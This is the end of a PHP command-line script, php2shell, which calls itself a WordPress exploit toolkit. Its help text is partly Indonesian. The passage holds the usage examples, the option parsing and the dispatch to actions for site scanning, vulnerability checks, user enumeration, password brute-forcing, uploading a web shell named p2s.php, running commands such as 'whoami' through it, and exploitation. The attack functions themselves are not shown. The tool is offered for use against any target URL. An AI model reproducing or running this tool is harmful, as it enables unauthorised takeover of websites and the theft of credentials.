        --timeout N       timeout HTTP (default 20)
        --ua STRING       custom user agent
        --json            output JSON
        --no-color        tanpa warna
        --debug           log debug
    -h, --help            bantuan ini

  Contoh:
    php php2shell.php -u http://site.com
    php php2shell.php -u http://site.com --path /blog vuln
    php php2shell.php -u http://site.com brute -U admin -P @wordlist.txt
    php php2shell.php -u http://site.com shell -U admin -P admin123
    php php2shell.php -u http://site.com cmd --cmd "whoami"
    php php2shell.php -u http://site.com exploit -U admin -P admin123

TXT;
    fwrite(STDOUT, col($t, 'w') . PHP_EOL);
}

function parse_args(array $argv) {
    $opts = [
        'url' => null, 'path' => '', 'action' => null,
        'cmd' => null, 'shell' => 'p2s.php', 'shell_url' => null,
        'users' => [], 'pass' => [],
        'timeout' => 20, 'ua' => '',
        'json' => false, 'color' => true, 'debug' => false, 'help' => false,
    ];
    $actions = ['scan', 'vuln', 'enum', 'brute', 'shell', 'cmd', 'exploit', 'selftest'];
    $i = 1; $n = count($argv);
    while ($i < $n) {
        $a = $argv[$i];
        if ($a === '-h' || $a === '--help') { $opts['help'] = true; }
        elseif ($a === '-u' || $a === '--url') { $opts['url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--path') { $opts['path'] = rtrim((string) ($argv[++$i] ?? ''), '/'); }
        elseif ($a === '-U' || $a === '--user') { $opts['users'] = array_merge($opts['users'], arr($argv[++$i] ?? '')); }
        elseif ($a === '-P' || $a === '--pass') { $opts['pass'] = array_merge($opts['pass'], arr($argv[++$i] ?? '')); }
        elseif ($a === '--cmd') { $opts['cmd'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--shell-name') { $opts['shell'] = (string) ($argv[++$i] ?? 'p2s.php'); }
        elseif ($a === '--shell-url') { $opts['shell_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--timeout') { $opts['timeout'] = (int) ($argv[++$i] ?? 20); }
        elseif ($a === '--ua') { $opts['ua'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--json') { $opts['json'] = true; }
        elseif ($a === '--no-color') { $opts['color'] = false; }
        elseif ($a === '--debug') { $opts['debug'] = true; }
        elseif (in_array($a, $actions, true)) { $opts['action'] = $a; }
        elseif (starts_with($a, '-')) { fwrite(STDERR, "option tidak dikenal: $a\n"); exit(1); }
        else { $opts['url'] = $opts['url'] ?: $a; }
        $i++;
    }
    return $opts;
}

$opts = parse_args($argv);
$G['color'] = $opts['color'] && getenv('NO_COLOR') === false;
$G['json'] = $opts['json'];
$G['debug'] = $opts['debug'];

if ($opts['help'] || (!$opts['url'] && $opts['action'] !== 'selftest')) {
    usage();
    exit($opts['url'] ? 0 : 1);
}

$url = $opts['url'];
if (!preg_match('#^https?://#i', $url)) $url = 'http://' . $url;
$url .= $opts['path'];
$h = new Http($url, $opts['timeout'], $opts['ua']);
$action = $opts['action'] ?: 'scan';

if (!$G['json']) fwrite(STDOUT, col("  php2shell v" . P2S_VERSION . " :: WordPress Exploit Toolkit\n", 'br') . PHP_EOL);
record('tool', ['name' => 'php2shell', 'version' => P2S_VERSION]);

try {
    switch ($action) {
        case 'scan':     cmd_scan($h, $opts); break;
        case 'vuln':     cmd_vuln($h, $opts); break;
        case 'enum':     cmd_enum($h, $opts); break;
        case 'brute':    cmd_brute($h, $opts); break;
        case 'shell':    cmd_shell($h, $opts); break;
        case 'cmd':      cmd_cmd($h, $opts); break;
        case 'exploit':  cmd_exploit($h, $opts); break;
        case 'selftest': cmd_selftest(); break;
        default: usage(); exit(1);
    }
} catch (Throwable $e) {
    bad('fatal: ' . $e->getMessage());
    if ($G['debug']) fwrite(STDERR, $e->getTraceAsString() . PHP_EOL);
    exit(1);
}

if ($G['json']) {
    fwrite(STDOUT, json_encode($G['data'], JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) . PHP_EOL);
}
